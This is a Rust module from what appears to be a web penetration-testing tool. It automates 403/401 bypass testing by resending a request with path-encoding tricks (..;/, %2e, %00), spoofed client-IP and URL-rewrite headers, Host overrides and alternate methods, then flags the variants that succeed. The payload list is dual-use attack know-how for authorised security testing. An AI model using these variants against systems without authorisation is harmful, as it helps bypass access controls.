//! 403 / 401 bypass tester: sends a request many ways (path normalisation tricks and
//! proxy/routing headers) and reports which variants escaped the Forbidden/Unauthorized.
//! Results (request + response of each variant) are kept so the UI can show them like
//! the Intruder results table. Reuses `client::send` and the per-host throttle.

use std::sync::atomic::{AtomicU64, Ordering};
use std::time::Duration;

use parking_lot::Mutex;
use serde::Serialize;
use tauri::{AppHandle, Emitter};

use crate::http::{self, Head, MessageView, Target};

#[derive(Serialize, Clone)]
pub struct BypassRow {
    pub idx: usize,
    pub technique: String,
    pub status: Option<u16>,
    pub length: Option<usize>,
    /// the baseline was 401/403 and this variant came back 2xx/3xx
    pub bypassed: bool,
    pub error: Option<String>,
}

struct BypassItem {
    row: BypassRow,
    target: Target,
    request: Vec<u8>,
    response: Option<Vec<u8>>,
}

#[derive(Serialize)]
pub struct BypassView {
    pub row: BypassRow,
    pub target: Target,
    pub request: MessageView,
    pub response: Option<MessageView>,
}

/// Returned by `bypass_run`; the rows then stream in as `bypass:row` events.
#[derive(Serialize)]
pub struct BypassStart {
    pub id: u64,
    pub total: usize,
}

/// One streamed `bypass:row` event: a finished variant, or the `done` marker.
#[derive(Serialize, Clone)]
struct BypassEvent {
    id: u64,
    total: usize,
    row: Option<BypassRow>,
    done: bool,
}

#[derive(Default)]
pub struct Bypasser {
    items: Mutex<Vec<BypassItem>>,
    gen: AtomicU64,
}

impl Bypasser {
    pub fn new() -> Self {
        Self { items: Mutex::new(Vec::new()), gen: AtomicU64::new(0) }
    }

    /// Starts a new run: bumps the generation (superseding any in-flight run), clears the
    /// stored items, and returns the new run id.
    pub fn begin(&self) -> u64 {
        let id = self.gen.fetch_add(1, Ordering::SeqCst) + 1;
        self.items.lock().clear();
        id
    }

    /// Cancels the current run (the streaming task stops at its next check).
    pub fn cancel(&self) {
        self.gen.fetch_add(1, Ordering::SeqCst);
    }

    fn push_emit(&self, app: &AppHandle, run_id: u64, total: usize, item: BypassItem) -> bool {
        if self.gen.load(Ordering::SeqCst) != run_id {
            return false;
        }
        let row = item.row.clone();
        self.items.lock().push(item);
        let _ = app.emit("bypass:row", BypassEvent { id: run_id, total, row: Some(row), done: false });
        true
    }

    /// Runs every variant, storing + emitting each as it completes (so the UI shows them
    /// flowing in, like Intruder). Stops early if a newer run superseded this one.
    pub async fn run_streaming(&self, app: AppHandle, target: Target, request: String, timeout: Duration, run_id: u64) {
        let total = count(&request);
        let job = crate::jobs::begin(crate::jobs::Start { kind: "bypass", id: run_id.to_string(), title: "403 bypass".into(), target: target.origin(), view: "bypasser", total: total as u64, ..Default::default() });
        self.run_inner(&app, target, request, timeout, run_id, &job.handle()).await;
        // also after a stop: the page (or whoever stopped it from the Jobs list) must see the end
        let _ = app.emit("bypass:row", BypassEvent { id: run_id, total, row: None, done: true });
        job.end(self.gen.load(Ordering::SeqCst) != run_id, None);
    }

    async fn run_inner(&self, app: &AppHandle, target: Target, request: String, timeout: Duration, run_id: u64, job: &crate::jobs::Handle) {
        let (method, target_str, version, headers, body) = split_req(&request);
        let (path, query) = match target_str.split_once('?') {
            Some((p, q)) => (p.to_string(), format!("?{q}")),
            None => (target_str.clone(), String::new()),
        };
        let probe_to = timeout.min(Duration::from_secs(8));
        let vars = variants(&method, &path, &query, &target_str, &version, &headers, &body);
        let total = vars.len() + 1;

        // baseline
        let base_raw = http::text_to_message(&request, true, true);
        let base = crate::client::send(&target, &base_raw, probe_to).await;
        let base_status = base.as_ref().ok().map(|e| e.status);
        let base_forbidden = matches!(base_status, Some(401) | Some(403));
        let base_resp = base.as_ref().ok().map(|e| e.response.clone());
        let base_item = BypassItem {
            row: BypassRow { idx: 0, technique: "Original request".into(), status: base_status, length: base_resp.as_deref().map(resp_len), bypassed: false, error: base.as_ref().err().map(|e| e.to_string()) },
            target: target.clone(),
            request: base_raw,
            response: base_resp,
        };
        if !self.push_emit(app, run_id, total, base_item) {
            return;
        }
        job.progress(1, total);
        let mut found = 0usize;

        let mut idx = 1usize;
        for (technique, text) in vars {
            job.label(&technique);
            job.gate(|| self.gen.load(Ordering::SeqCst) != run_id).await;
            if self.gen.load(Ordering::SeqCst) != run_id {
                return;
            }
            crate::throttle::wait(&target.host).await;
            let raw = http::text_to_message(&text, true, true);
            let (row, response) = match crate::client::send(&target, &raw, probe_to).await {
                Ok(ex) => {
                    let status = ex.status;
                    let bypassed = base_forbidden && (200..400).contains(&status);
                    (BypassRow { idx, technique, status: Some(status), length: Some(resp_len(&ex.response)), bypassed, error: None }, Some(ex.response))
                }
                Err(e) => (BypassRow { idx, technique, status: None, length: None, bypassed: false, error: Some(e.to_string()) }, None),
            };
            found += row.bypassed as usize;
            if !self.push_emit(app, run_id, total, BypassItem { row, target: target.clone(), request: raw, response }) {
                return;
            }
            idx += 1;
            job.progress(idx, total);
            job.found(found);
        }
    }

    pub fn get(&self, idx: usize) -> Option<BypassView> {
        let items = self.items.lock();
        let it = items.iter().find(|i| i.row.idx == idx)?;
        Some(BypassView {
            row: it.row.clone(),
            target: it.target.clone(),
            request: http::view(&it.request),
            response: it.response.as_deref().map(http::view),
        })
    }
}

// ---------------------------------------------------------------------------- variants

fn split_req(text: &str) -> (String, String, String, Vec<String>, String) {
    let norm = text.replace("\r\n", "\n");
    let (head, body) = match norm.split_once("\n\n") {
        Some((h, b)) => (h.to_string(), b.to_string()),
        None => (norm.trim_end_matches('\n').to_string(), String::new()),
    };
    let mut lines = head.lines();
    let first = lines.next().unwrap_or("");
    let mut it = first.split_whitespace();
    let method = it.next().unwrap_or("GET").to_string();
    let target = it.next().unwrap_or("/").to_string();
    let version = it.next().unwrap_or("HTTP/1.1").to_string();
    let headers: Vec<String> = lines.map(|l| l.to_string()).collect();
    (method, target, version, headers, body)
}

fn build(method: &str, target: &str, version: &str, headers: &[String], body: &str) -> String {
    let mut s = format!("{method} {target} {version}\n");
    for h in headers {
        s.push_str(h);
        s.push('\n');
    }
    s.push('\n');
    s.push_str(body);
    s
}

fn set_header(headers: &[String], name: &str, value: &str) -> Vec<String> {
    let mut found = false;
    let mut out: Vec<String> = headers
        .iter()
        .map(|l| {
            if l.split_once(':').map_or(false, |(k, _)| k.trim().eq_ignore_ascii_case(name)) {
                found = true;
                format!("{name}: {value}")
            } else {
                l.clone()
            }
        })
        .collect();
    if !found {
        out.push(format!("{name}: {value}"));
    }
    out
}

fn resp_len(raw: &[u8]) -> usize {
    let bs = http::split_head(raw);
    let head = Head::parse(&raw[..bs]);
    http::decode_body(&head, &raw[bs..]).0.len()
}

/// Total requests a run will send (baseline + all variants), for the progress bar.
pub fn count(request: &str) -> usize {
    let (method, target_str, version, headers, body) = split_req(request);
    let (path, query) = match target_str.split_once('?') {
        Some((p, q)) => (p.to_string(), format!("?{q}")),
        None => (target_str.clone(), String::new()),
    };
    variants(&method, &path, &query, &target_str, &version, &headers, &body).len() + 1
}

fn variants(method: &str, path: &str, query: &str, target: &str, version: &str, headers: &[String], body: &str) -> Vec<(String, String)> {
    let seg = path.trim_start_matches('/');
    let mut out: Vec<(String, String)> = Vec::new();

    let path_variants: Vec<(&str, String)> = vec![
        ("trailing slash", format!("{path}/")),
        ("trailing /.", format!("{path}/.")),
        ("trailing /..;/", format!("{path}/..;/")),
        ("leading //", format!("/{path}")),
        ("trailing //", format!("{path}//")),
        ("/./ prefix", format!("/.{path}")),
        ("/;/ segment", format!("/;{path}")),
        ("/.;/ segment", format!("/.;{path}")),
        ("%2e prefix", format!("/%2e{path}")),
        ("double-encoded %252e", format!("/%252e{path}")),
        ("trailing %2f", format!("{path}%2f")),
        ("uppercase", format!("/{}", seg.to_uppercase())),
        ("trailing dot", format!("{path}.")),
        ("trailing %20", format!("{path}%20")),
        ("trailing %09", format!("{path}%09")),
        ("trailing %00", format!("{path}%00")),
        ("trailing ;", format!("{path};")),
        ("trailing ..;", format!("{path}..;")),
        (".json extension", format!("{path}.json")),
        (".html extension", format!("{path}.html")),
        ("fullwidth slash %ef%bc%8f", format!("/%ef%bc%8f{seg}")),
        ("trailing ~", format!("{path}~")),
    ];
    for (label, np) in path_variants {
        out.push((format!("path · {label}  ({np})"), build(method, &format!("{np}{query}"), version, headers, body)));
    }

    for h in [
        "X-Originating-IP", "X-Forwarded-For", "X-Forwarded", "Forwarded-For", "X-Remote-IP", "X-Remote-Addr", "X-ProxyUser-Ip", "Client-IP", "True-Client-IP", "Cluster-Client-IP", "X-Client-IP", "X-Real-IP", "X-Forwarded-Host",
    ] {
        let mut hs = headers.to_vec();
        hs.push(format!("{h}: 127.0.0.1"));
        out.push((format!("header · {h}: 127.0.0.1"), build(method, target, version, &hs, body)));
    }

    for h in ["X-Original-URL", "X-Rewrite-URL", "X-Override-URL"] {
        let mut hs = headers.to_vec();
        hs.push(format!("{h}: {path}"));
        out.push((format!("header · {h}: {path}  (request /)"), build(method, &format!("/{query}"), version, &hs, body)));
    }

    for host in ["localhost", "127.0.0.1"] {
        let hs = set_header(headers, "Host", host);
        out.push((format!("header · Host: {host}"), build(method, target, version, &hs, body)));
    }

    for m in ["POST", "HEAD", "OPTIONS", "PUT", "PATCH", "TRACE", "FOO"] {
        if !m.eq_ignore_ascii_case(method) {
            out.push((format!("method · {m}"), build(m, target, version, headers, body)));
        }
    }

    out
}
